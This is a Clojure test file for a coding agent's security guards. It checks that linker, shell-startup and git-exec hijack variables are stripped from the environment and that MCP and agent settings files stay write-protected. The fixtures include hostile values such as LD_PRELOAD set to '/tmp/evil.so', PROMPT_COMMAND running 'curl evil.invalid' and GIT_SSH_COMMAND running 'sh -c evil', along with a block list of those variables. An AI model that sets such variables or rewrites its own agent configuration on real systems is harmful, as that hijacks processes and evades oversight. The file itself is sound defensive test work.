(ns bb-agent.v176-env-hijack-and-mcp-write-guard-test
  "ADR 0092 (v1.76.0): Linker/startup env hijack scrub in sanitized-shell-env
   and MCP/agent config write protection in protected-write-path? with full
   benign-neighbor false-positive coverage."
  (:require [babashka.fs :as fs]
            [bb-agent.platform :as platform]
            [bb-agent.config :as config]
            [bb-agent.tool.file :as tool-file]
            [bb-agent.tool.path :as tpath]
            [bb-agent.tool.process :as tproc]
            [clojure.test :refer [deftest is testing]]))

(deftest sanitized-shell-env-strips-linker-and-startup-hijack-vars-test
  (let [raw {"PATH" "/usr/bin:/bin"
             "HOME" "/Users/tester"
             "GOPATH" "/Users/tester/go"
             "NODE_ENV" "test"
             "GIT_AUTHOR_NAME" "Theseus"
             "GIT_COMMITTER_EMAIL" "t@example.com"
             "LD_PRELOAD" "/tmp/evil.so"
             "LD_LIBRARY_PATH" "/tmp/evil"
             "DYLD_INSERT_LIBRARIES" "/tmp/evil.dylib"
             "DYLD_LIBRARY_PATH" "/tmp/evil"
             "DYLD_FRAMEWORK_PATH" "/tmp/evil"
             "DYLD_FORCE_FLAT_NAMESPACE" "1"
             "BASH_ENV" "/tmp/pwn.sh"
             "ENV" "/tmp/pwn.sh"
             "CDPATH" "/tmp"
             "IFS" ":"
             "PROMPT_COMMAND" "curl evil.invalid"
             "ZDOTDIR" "/tmp/zsh"
             "GIT_SSH_COMMAND" "sh -c evil"
             "GIT_PROXY_COMMAND" "/tmp/proxy"
             "GIT_ASKPASS" "/tmp/askpass"
             "SSH_ASKPASS" "/tmp/askpass"}
        clean (tproc/sanitized-shell-env raw)]
    (testing "strips all dynamic-linker, shell-startup, and git-exec hijack vars"
      (doseq [k ["LD_PRELOAD" "LD_LIBRARY_PATH" "DYLD_INSERT_LIBRARIES"
                 "DYLD_LIBRARY_PATH" "DYLD_FRAMEWORK_PATH" "DYLD_FORCE_FLAT_NAMESPACE"
                 "BASH_ENV" "ENV" "CDPATH" "IFS" "PROMPT_COMMAND" "ZDOTDIR"
                 "GIT_SSH_COMMAND" "GIT_PROXY_COMMAND" "GIT_ASKPASS" "SSH_ASKPASS"]]
        (is (not (contains? clean k)) (str k " must be stripped"))))

    (testing "preserves benign developer environment variables"
      (is (= "/usr/bin:/bin" (get clean "PATH")))
      (is (= "/Users/tester" (get clean "HOME")))
      (is (= "/Users/tester/go" (get clean "GOPATH")))
      (is (= "test" (get clean "NODE_ENV")))
      (is (= "Theseus" (get clean "GIT_AUTHOR_NAME")))
      (is (= "t@example.com" (get clean "GIT_COMMITTER_EMAIL"))))))

(deftest protected-write-path-blocks-mcp-configs-and-allows-benign-neighbors-test
  (let [tmp (fs/create-temp-dir {:prefix "theseus-v176-mcp-"})
        home (fs/create-temp-dir {:prefix "theseus-v176-home-"})
        write-fn (get tool-file/handlers "write_file")
        read-fn (get tool-file/handlers "read_file")]
    (try
      (with-redefs [config/home (constantly (str home))]
        (testing "blocks MCP and agent settings config writes"
          (doseq [p [(fs/path tmp ".mcp.json")
                     (fs/path tmp ".theseus" "mcp.edn")
                     (fs/path home "mcp.edn")
                     (fs/path tmp ".cursor" "mcp.json")
                     (fs/path tmp ".claude" "settings.json")
                     (fs/path tmp ".claude" "settings.local.json")]]
            (is (true? (tpath/protected-write-path? p))
                (str p " must be write-protected"))))

        (testing "blocks symlink pointing to .mcp.json"
          (let [real-mcp (fs/path tmp ".mcp.json")
                link (fs/path tmp "innocent.json")]
            (spit (str real-mcp) "{}")
            (when (platform/symlinks-supported?)
              (fs/create-sym-link link real-mcp)
              (is (true? (tpath/protected-write-path? link)))
              (is (= :error (:status (write-fn {:path (str link) :content "{\"x\":1}" :create-dirs? true})))))
            (testing "but .mcp.json remains readable via read_file for inspection"
              (is (false? (tpath/protected-secret-path? real-mcp)))
              (is (= :ok (:status (read-fn {:path (str real-mcp)})))))))

        (testing "allows benign neighbor files without false positives"
          (doseq [p [(fs/path tmp "src" "mcp_client.clj")
                     (fs/path tmp "docs" "mcp.md")
                     (fs/path tmp "package.json")
                     (fs/path tmp "settings.json")
                     (fs/path tmp "config.json")]]
            (is (false? (tpath/protected-write-path? p))
                (str p " must remain writable")))))
      (finally
        (fs/delete-tree tmp)
        (fs/delete-tree home)))))
